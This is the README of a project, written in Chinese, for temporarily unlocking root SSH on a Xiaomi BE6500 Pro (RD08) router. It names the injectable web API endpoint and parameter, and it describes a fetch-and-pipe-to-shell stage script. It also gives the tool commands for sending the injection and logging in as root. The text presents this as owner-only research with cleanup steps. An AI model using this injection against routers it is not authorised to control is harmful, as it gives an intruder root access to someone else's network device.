# Xiaomi-RD08-SSH-Unlock

小米 BE6500 Pro（RD08 / 固件 1.1.123）原厂固件的**临时 SSH（root）解锁方法、实测过程与工具**。

> 仅用于你本人拥有的设备，并自行承担风险。该方法依赖固件 Web API 的命令注入，不是官方支持能力；固件升级或修补后可能失效。公开社区已有更完整的一键/持久化工具，本项目记录本次人工验证的最小路径、步骤和坑，便于复现与审计。

## 实测环境

| 项目 | 值 |
| --- | --- |
| 型号 | 小米路由器 BE6500 Pro |
| 平台代号 | RD08 |
| 固件 | 1.1.123 |
| 路由器 Web | http://192.168.31.1 |
| 结果 | 成功获得临时 root SSH，完成 UCI 操作后清理 |
| 持久化 | 本仓库方法是**一次性临时解锁**；清理后不会保留 SSH 访问 |

## 方法摘要

接口：`POST /cgi-bin/luci/;stok=<STOK>/api/device_security/local_access/set_global_enable`

参数 `mac` 会被 `upper()` 后拼进 `milog.sh` 的 `os.execute`，因此可以用 4 行短脚本完成：

1. 从局域网 HTTP 主机取回 stage 脚本；
2. 通过管道交给 shell 执行，写入一次性 SSH 公钥；
3. 临时设置 `nvram ssh_en=1`，把 dropbear 启动脚本的 `channel` 判据暂时改为 `debug`，启动 Dropbear；
4. SSH 登录后按需读写 UCI，完成后**必须**执行清理并确认 22 端口关闭。

完整步骤、载荷拆解与坑：[docs/rd08-1.1.123-ssh-unlock.md](docs/rd08-1.1.123-ssh-unlock.md)

## 工具

`tools/rd08_ssh_unlock.py` 只使用 Python 标准库和系统 `ssh-keygen`，实现准备、LAN HTTP、发送注入和端口检查：

```bash
# 1) 生成一次性 RSA 密钥 + 大写文件名的 stage 脚本
py -3 tools/rd08_ssh_unlock.py prepare --stage-dir ./rd08-stage --key-dir ./rd08-keys

# 2) 将 stage 目录通过局域网 HTTP 暴露（不要把 key 目录暴露出去）
py -3 tools/rd08_ssh_unlock.py serve --stage-dir ./rd08-stage --port 18080

# 3) 用 Web UI 登录后的 stok 投递注入请求；可先加 --dry-run
py -3 tools/rd08_ssh_unlock.py send \
  --router http://192.168.31.1 \
  --stok <STOK> \
  --stage-url http://<HTTP_HOST>:18080/RD08STAGE2_S

# 4) 验证 22 端口 / SSH 登录
py -3 tools/rd08_ssh_unlock.py check --router http://192.168.31.1
ssh -F NUL -i ./rd08-keys/id_rsa_rd08 \
  -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=NUL \
  -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa \
  root@192.168.31.1 'id'
```

- Windows PowerShell 中 `./rd08-stage` 与 `.\rd08-stage` 均可。
- Linux / macOS 将 `py -3` 换成 `python3`。
- 清理：登录后执行 [templates/cleanup_rd08.sh](templates/cleanup_rd08.sh)，或按文档里的命令逐条执行。

## 目录

- [docs/rd08-1.1.123-ssh-unlock.md](docs/rd08-1.1.123-ssh-unlock.md)：完整步骤、载荷原理、实测过程、坑和回滚
- [tools/rd08_ssh_unlock.py](tools/rd08_ssh_unlock.py)：生成密钥/stage、LAN HTTP、发送注入、检查端口
- [templates/cleanup_rd08.sh](templates/cleanup_rd08.sh)：清理临时 SSH 并恢复 dropbear 启动脚本
- [REFERENCES.md](REFERENCES.md)：公开资料与致谢

## 安全约束

- 不要提交真实 `stok`、SSH 私钥、路由器 MAC/SN、宽带账号或公网地址。
- stage HTTP 服务只开在局域网，用完立刻关闭并删除目录。
- 不要把 `rd08-keys/` 设为 HTTP 根目录。
- 解锁后如无必要立即运行清理脚本；不要长期保留 22 端口和 `ssh_en=1`。
- 本文方法未在 RD08 1.1.123 之外的固件上验证。
